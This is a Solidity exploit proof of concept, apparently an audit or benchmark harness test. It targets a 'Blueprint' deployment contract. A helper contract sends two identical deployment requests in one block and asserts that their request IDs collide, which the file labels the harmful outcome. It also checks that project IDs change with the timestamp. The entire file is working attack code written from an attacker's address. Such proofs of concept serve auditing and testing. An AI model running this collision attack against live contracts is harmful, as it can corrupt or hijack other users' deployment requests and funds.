// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintDeploy_185_L12_r1 {
    function createProjectIDAndDeploymentRequest(
        bytes32 projectId,
        string memory base64Proposal,
        string memory serverURL
    ) external returns (bytes32 requestID);
}

contract BatchDeployCaller_185_L12_r1 {
    function tryTwice(
        address bp,
        bytes32 projectId,
        string memory base64Proposal,
        string memory serverURL
    ) external returns (bool ok, bytes32 id1, bytes32 id2) {
        try IBlueprintDeploy_185_L12_r1(bp).createProjectIDAndDeploymentRequest(projectId, base64Proposal, serverURL) returns (
            bytes32 _id1
        ) {
            id1 = _id1;
            try IBlueprintDeploy_185_L12_r1(bp).createProjectIDAndDeploymentRequest(projectId, base64Proposal, serverURL) returns (
                bytes32 _id2
            ) {
                id2 = _id2;
                ok = true;
            } catch {
                ok = false;
            }
        } catch {
            ok = false;
        }
    }
}

contract Exploit_185_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);

        // Multi-block boundary: timestamp changes, so IDs differ.
        vm.warp(1000);
        vm.prank(attacker);
        bytes32 p1 = blueprint.createProjectID();

        vm.warp(1001);
        vm.prank(attacker);
        bytes32 p2 = blueprint.createProjectID();

        assertTrue(p1 != p2, "timestamp did not change project ID");

        // Same-block batching attempt: two identical deployment requests in one tx.
        BatchDeployCaller_185_L12_r1 batch = new BatchDeployCaller_185_L12_r1();
        bytes32 projectId = keccak256("same-block-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        vm.warp(2000);
        vm.prank(attacker);
        (bool ok, bytes32 id1, bytes32 id2) =
            batch.tryTwice(address(blueprint), projectId, proposal, serverURL);

        // Harmful outcome: both calls succeed and collide.
        assertTrue(ok, "same-block collision did not occur");
        assertEq(id1, id2, "request IDs did not collide");
    }
}
